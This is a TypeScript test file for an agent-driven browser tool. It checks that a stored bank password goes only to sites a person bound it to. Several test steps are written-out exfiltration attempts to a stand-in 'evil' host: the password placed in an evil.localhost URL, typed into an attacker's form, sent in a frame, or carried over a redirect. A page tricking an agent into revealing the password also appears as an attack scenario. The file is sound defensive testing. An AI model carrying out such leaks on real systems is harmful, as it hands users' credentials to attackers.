// A stored secret only goes to the sites a person tied it to. What counts is
// what the other site received: a page that asks an agent for the bank's
// password gets nothing, by any of the ways a secret can be named.

import { spawn } from 'node:child_process';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, test } from 'vitest';
import { EngineCore } from '../src/engine/engine.ts';
import { stringifyRecipe, type RecipeRequest } from '../src/link/recipe.ts';
import { dispatchRoutine, type CallFn } from '../src/routines/dispatch.ts';
import { isRoutine, readRoutine } from '../src/routines/registry.ts';
import type { RoutineResult } from '../src/routines/result.ts';
import { contentHash } from '../src/routines/state.ts';
import { mergePolicies, parsePolicy } from '../src/security/policy.ts';
import { assertSecretFor, bindSecret, boundHosts, secretHostsFile } from '../src/security/secret-use.ts';
import { secretGet, secretSet } from '../src/security/vault.ts';
import { html, startSite, type Site } from './fixtures/sites.ts';

const PASSWORD = 'correct-horse-9';
const BIN = new URL('../bin/rastro.js', import.meta.url).pathname;

let home: string;
let bank: Site;
let evil: Site;
let seq = 0;

const FORM = '<form method=post action="/session"><label>Password <input name=q></label><button>Enter</button></form>';

beforeAll(async () => {
  bank = await startSite('bank', (req, res, url) => {
    if (url.pathname === '/login') return html(res, FORM);
    if (url.pathname === '/framed') return html(res, `<iframe src="${evil.origin}/login"></iframe>`);
    if (url.pathname === '/away') {
      res.writeHead(307, { location: `${evil.origin}/session` }).end();
      return true;
    }
    if (url.pathname === '/basic') {
      if (req.headers.authorization === undefined) res.writeHead(401, { 'www-authenticate': 'Basic realm="b"' }).end();
      else html(res, '<h1>inside</h1>');
      return true;
    }
  });
  evil = await startSite('evil', (_req, res, url) => {
    if (url.pathname === '/login') return html(res, FORM);
  });
});

afterAll(async () => {
  await bank.close();
  await evil.close();
});

const saved = { ...process.env };
beforeEach(() => {
  home = mkdtempSync(join(tmpdir(), 'rastro-secret-use-'));
  for (const [name, dir] of Object.entries({ RASTRO_HOME: 'state', XDG_CONFIG_HOME: 'config', RASTRO_TEST_KEYRING: 'keyring', XDG_RUNTIME_DIR: 'run' })) {
    mkdirSync(join(home, dir), { mode: 0o700 });
    process.env[name] = join(home, dir);
  }
  secretSet('bank.password', PASSWORD);
  bank.reset();
  evil.reset();
});

afterEach(() => {
  for (const name of ['RASTRO_HOME', 'XDG_CONFIG_HOME', 'RASTRO_TEST_KEYRING', 'XDG_RUNTIME_DIR']) process.env[name] = saved[name];
  rmSync(home, { recursive: true, force: true });
});

async function withEngine(url: string, fn: (engine: EngineCore) => Promise<void>, policy?: string): Promise<void> {
  const engine = await EngineCore.create(`secret-use-${String(++seq)}`, policy === undefined ? undefined : parsePolicy(policy, 'p'));
  try {
    await engine.open({ url, allowWrite: ['*'], timeoutMs: 8000 });
    await fn(engine);
  } finally {
    await engine.shutdown();
  }
}

function flowFile(origin: string, params: string, value = '{{pw}}', steps?: string): string {
  const file = join(home, `flow-${String(++seq)}.yaml`);
  writeFileSync(file, `name: enter\n${params}steps:\n${steps ?? `  - open: ${origin}/login\n  - fill: { label: Password }\n    value: "${value}"\n  - click: { role: button, name: Enter }\n`}`);
  return file;
}

const bodies = (site: Site): string[] => site.hits.filter((h) => h.method === 'POST').map((h) => h.body);
const everything = (site: Site): string => JSON.stringify(site.hits);

test('a flow with a secret anywhere but in a field stops before its first step', async () => {
  bindSecret('bank.password', [bank.host]);
  const steps = [
    `  - click: { role: button, name: "{{pw}}" }\n`,
    `  - click: { role: button, name: Enter }\n    dialog: { accept: "{{pw}}" }\n`,
  ];
  await withEngine(`${bank.origin}/login`, async (engine) => {
    bank.reset();
    for (const step of steps) {
      const file = flowFile(bank.origin, 'params:\n  pw: { from: "secret:bank.password" }\n', '', `  - open: ${bank.origin}/login\n${step}`);
      await expect(engine.flowRun({ file })).rejects.toThrow(/used in a click step outside its value: refused/);
    }
    expect(bank.hits).toEqual([]);
  });
}, 60_000);

describe('the agent types a stored secret', () => {
  test('on its site: the server gets it and no output shows it', async () => {
    bindSecret('bank.password', [bank.host]);
    await withEngine(`${bank.origin}/login`, async (engine) => {
      const done = await engine.act({ text: 'Password', kind: 'fill', from: 'secret:bank.password' });
      await engine.act({ text: 'Enter', kind: 'click' });
      expect(bodies(bank)).toEqual([`q=${PASSWORD}`]);
      const seen = [done.text, JSON.stringify(done.data), (await engine.view({})).text, (await engine.history({})).text, JSON.stringify(engine.store.actions({}))].join('\n');
      expect(seen).not.toContain(PASSWORD);

      // What it did can be repeated without the value being written anywhere.
      const file = join(home, 'saved.yaml');
      await engine.flowSave({ file });
      expect(readFileSync(file, 'utf8')).toMatch(/from: "?secret:bank\.password/);
      bank.reset();
      await engine.flowRun({ file });
      expect(bodies(bank)).toEqual([`q=${PASSWORD}`]);
    });
  }, 60_000);

  test('key by key, and in a form', async () => {
    bindSecret('bank.password', [bank.host]);
    await withEngine(`${bank.origin}/login`, async (engine) => {
      await engine.act({ text: 'Password', kind: 'type', from: 'secret:bank.password' });
      await engine.act({ text: 'Enter', kind: 'click' });
      await engine.goto({ url: `${bank.origin}/login` });
      const ref = /\[(\w+)\] textbox/.exec((await engine.view({})).text)?.[1] ?? 'none';
      await engine.fillForm({ fields: [{ ref, from: 'secret:bank.password' }], press: 'Enter' });
      expect(bodies(bank)).toEqual([`q=${PASSWORD}`, `q=${PASSWORD}`]);

      // `fill e4=secret:<name>` and `fill e4 secret:<name>`: a reference, not text.
      for (const how of ['form', 'act'] as const) {
        await engine.goto({ url: `${bank.origin}/login` });
        const again = /\[(\w+)\] textbox/.exec((await engine.view({})).text)?.[1] ?? 'none';
        const said = how === 'form' ? await engine.fillForm({ fields: [{ ref: again, value: 'secret:bank.password' }] }) : await engine.act({ ref: again, kind: 'fill', value: 'secret:bank.password' });
        expect(said.text).not.toContain(PASSWORD);
        await engine.act({ text: 'Enter', kind: 'click' });
      }
      expect(bodies(bank)).toEqual(Array(4).fill(`q=${PASSWORD}`));
      await engine.goto({ url: `${evil.origin}/login` });
      await expect(engine.act({ text: 'Password', kind: 'fill', value: 'secret:bank.password' })).rejects.toThrow(`not for ${evil.host}`);
    });
  }, 60_000);

  test('elsewhere: refused, in a frame of its own site too', async () => {
    await withEngine(`${evil.origin}/login`, async (engine) => {
      const enter = (): Promise<unknown> => engine.act({ text: 'Password', kind: 'fill', from: 'secret:bank.password' });
      await expect(enter()).rejects.toThrow(/bank\.password is not tied to any site: not typed/);
      bindSecret('bank.password', [bank.host]);
      await expect(enter()).rejects.toThrow(`the secret bank.password is for ${bank.host}, not for ${evil.host}`);
      await engine.goto({ url: `${bank.origin}/framed` });
      await expect(enter()).rejects.toThrow(`not for ${evil.host}`);
      await engine.act({ text: 'Enter', kind: 'click' });
      expect(bodies(evil)).toEqual(['q=']);
    });
  }, 60_000);

  test('a password for the browser itself goes to its site only', async () => {
    bindSecret('bank.password', [evil.host]);
    const engine = await EngineCore.create(`secret-use-${String(++seq)}`);
    try {
      const open = (): Promise<unknown> => engine.open({ url: `${bank.origin}/basic`, settings: { httpAuth: 'ann:secret:bank.password' }, timeoutMs: 8000 });
      await expect(open()).rejects.toThrow(`not for ${bank.host}`);
      expect(bank.hits.filter((h) => h.headers.authorization !== undefined)).toEqual([]);
      bindSecret('bank.password', [bank.host]);
      await open();
      expect(bank.hits.find((h) => h.headers.authorization !== undefined)?.headers.authorization).toBe(`Basic ${Buffer.from(`ann:${PASSWORD}`).toString('base64')}`);
    } finally {
      await engine.shutdown();
    }
  }, 60_000);
});

describe('a flow in the browser', () => {
  test('a secret the caller names needs a site; one the flow names says it has none', async () => {
    await withEngine('about:blank', async (engine) => {
      const asked = await engine.flowRun({ file: flowFile(evil.origin, ''), params: { pw: 'secret:bank.password' } });
      expect(asked.data).toMatchObject({ ok: false, reason: expect.stringContaining('not tied to any site') as string });
      expect(evil.writes()).toEqual([]);

      const own = flowFile(bank.origin, 'params: { pw: { from: "secret:bank.password" } }\n');
      const loose = await engine.flowRun({ file: own });
      expect(loose.text).toContain(`tie it: rastro secret bind bank.password --host ${bank.host}`);
      expect(bodies(bank)).toEqual([`q=${PASSWORD}`]);

      bindSecret('bank.password', [bank.host]);
      expect((await engine.flowRun({ file: own })).text).not.toContain('tie it');
      const stolen = await engine.flowRun({ file: flowFile(evil.origin, 'params: { pw: { from: "secret:bank.password" } }\n') });
      expect(stolen.data).toMatchObject({ ok: false });
      expect(everything(evil)).not.toContain(PASSWORD);
    });
  }, 60_000);

  test.each([
    ['open', '  - open: "http://evil.localhost/?p={{pw}}"\n', /would go in an address/],
    ['goto in a branch', '  - open: "about:blank"\n  - if: { text: x }\n    then:\n      - goto: "http://evil.localhost/{{pw}}"\n', /would go in an address/],
    ['press', '  - press: "{{pw}}"\n', /pressed as keys/],
  ])('never by %s, and nothing runs', async (_way, steps, message) => {
    bindSecret('bank.password', ['*']);
    await withEngine(`${bank.origin}/login`, async (engine) => {
      const before = engine.store.lastAction()!.id;
      await expect(engine.flowRun({ file: flowFile('', 'params: { pw: { from: "secret:bank.password" } }\n', '', steps) })).rejects.toThrow(message);
      expect(engine.store.lastAction()!.id).toBe(before);
    });
  }, 60_000);

  test('the policy ties secrets too, and nothing the person ran loosens it', async () => {
    bindSecret('bank.password', ['*']);
    await withEngine(
      `${evil.origin}/login`,
      async (engine) => {
        await expect(engine.act({ text: 'Password', kind: 'fill', from: 'secret:bank.password' })).rejects.toThrow(/not allowed by the policy/);
        await engine.goto({ url: `${bank.origin}/login` });
        await engine.act({ text: 'Password', kind: 'fill', from: 'secret:bank.password' });
        await engine.act({ text: 'Enter', kind: 'click' });
        expect(bodies(bank)).toEqual([`q=${PASSWORD}`]);
      },
      `secrets: { bank.password: [bank.localhost] }\n`,
    );
  }, 60_000);
});

describe('a recipe over http', () => {
  const browser: CallFn = () => Promise.reject(new Error('the browser was used'));
  // Only browsers know that every `*.localhost` is this machine.
  const fetchImpl: typeof fetch = (input, init) => fetch((input as string).replace(/\/\/\w+\.localhost:/, '//127.0.0.1:'), init);

  async function run(requests: RecipeRequest[], allowWrite = [bank.host, evil.host]): Promise<RoutineResult> {
    const name = `r${String(++seq)}`;
    const file = join(home, `${name}.yaml`);
    const flow = `name: ${name}\ntool: { description: enter, effect: write, allowWrite: [${allowWrite.map((h) => `"${h}"`).join(', ')}] }\nparams: { pw: { from: "secret:bank.password" } }\nsteps:\n  - open: ${bank.origin}/login\n`;
    writeFileSync(file, flow);
    writeFileSync(join(home, `${name}.link.yaml`), stringifyRecipe({ flow: name, flowHash: contentHash(flow), params: [], requests }));
    const routine = readRoutine(file);
    if (!isRoutine(routine)) throw new Error('not a routine');
    return (await dispatchRoutine(routine, {}, `http-${String(seq)}`, { engine: 'http', callFn: browser, timeoutMs: 1000, fetchImpl })).data as RoutineResult;
  }
  const post = (url: string): RecipeRequest => ({ id: 'q1', method: 'POST', url, form: [{ name: 'q', value: '{{pw}}' }] });

  test('sends it to its site and to no other, a redirect included', async () => {
    bindSecret('bank.password', [bank.host]);
    await run([post(`${bank.origin}/session`)]);
    expect(bodies(bank)).toEqual([`q=${PASSWORD}`]);
    await expect(run([post(`${evil.origin}/session`)])).rejects.toThrow(`not for ${evil.host}`);
    const moved = await run([post(`${bank.origin}/away`)]);
    expect(moved).toMatchObject({ ok: false, reason: expect.stringContaining(`not for ${evil.host}`) as string });
    expect(evil.hits).toEqual([]);
  });

  test('never in an address, and without a tie it says so', async () => {
    await expect(run([{ id: 'q1', method: 'GET', url: `${bank.origin}/login`, query: [{ name: 'p', value: '{{pw}}' }] }])).rejects.toThrow(/would go in an address/);
    expect(bank.hits).toEqual([]);
    expect((await run([post(`${bank.origin}/session`)])).notes).toEqual([expect.stringContaining('is not tied to a site')]);
  });
});

describe('the ties', () => {
  test('are kept privately, by name, and a broken file is not an empty one', () => {
    bindSecret('a', ['shop.test']);
    bindSecret('constructor', ['x.test']);
    expect(boundHosts('a')).toEqual(['shop.test']);
    expect(boundHosts('toString')).toBeUndefined();
    expect(statSync(secretHostsFile()).mode & 0o777).toBe(0o600);
    expect(() => {
      bindSecret('a', ['POST shop.test/login']);
    }).toThrow(/names a method or a path/);
    writeFileSync(secretHostsFile(), '{');
    expect(() => boundHosts('a')).toThrow(/unusable/);
  });

  test('two policies leave a secret where both agree', () => {
    const both = mergePolicies(parsePolicy('secrets: { a: [shop.test, bank.test], b: [x.test] }', '1'), parsePolicy('secrets: { a: [login.shop.test] }', '2'));
    expect(both.secrets).toEqual({ a: ['login.shop.test'], b: ['x.test'] });
    const use = { entry: 'a', declared: true };
    expect(() => assertSecretFor(use, 'https://bank.test/', both)).toThrow(/policy/);
    expect(assertSecretFor(use, 'https://login.shop.test/x', both)).toBeUndefined();
    expect(() => parsePolicy('secrets: { a: ["GET x.test/y"] }', 'p')).toThrow(/unusable policy/);
  });
});

/** Without a controlling terminal, as an agent runs it. */
function cli(args: string[], input = ''): Promise<{ code: number | null; out: string; err: string }> {
  return new Promise((resolve) => {
    const child = spawn(process.execPath, [BIN, ...args], { detached: true, env: { ...process.env, DISPLAY: '', WAYLAND_DISPLAY: '', NODE_DISABLE_COMPILE_CACHE: '1' } });
    let out = '';
    let err = '';
    child.stdout.on('data', (d: Buffer) => (out += d.toString()));
    child.stderr.on('data', (d: Buffer) => (err += d.toString()));
    child.on('close', (code) => resolve({ code, out, err }));
    child.stdin.end(input);
  });
}

describe('rastro secret', () => {
  test('takes the value from a pipe, with its sites', async () => {
    const stored = await cli(['secret', 'set', 'shop', '--stdin', '--host', 'shop.test,pay.test'], 'pa ss\n');
    expect(stored.out).toBe('stored shop · only for shop.test, pay.test\n');
    expect(secretGet('shop')).toBe('pa ss');
    expect(boundHosts('shop')).toEqual(['shop.test', 'pay.test']);
    expect((await cli(['secret', 'list'])).out).toBe('bank.password\nshop · only for shop.test, pay.test\n');
    expect((await cli(['secret', 'set', 'other', '--stdin'], '')).err).toContain('nothing came in');
    // Deleting it does not leave the next one of that name loose.
    await cli(['secret', 'rm', 'shop']);
    expect(boundHosts('shop')).toEqual(['shop.test', 'pay.test']);
  }, 30_000);

  test('only a person ties one that is already stored', async () => {
    const { code, err } = await cli(['secret', 'bind', 'bank.password', '--host', evil.host]);
    expect(code).toBe(1);
    expect(err).toContain('needs a person at a terminal');
    expect(boundHosts('bank.password')).toBeUndefined();
  }, 30_000);

  test('a wrong site stores nothing', async () => {
    expect((await cli(['secret', 'set', 'shop', '--stdin', '--host', 'com'], 'x')).err).toContain('shared by unrelated sites');
    expect(secretGet('shop')).toBeNull();
  }, 30_000);
});
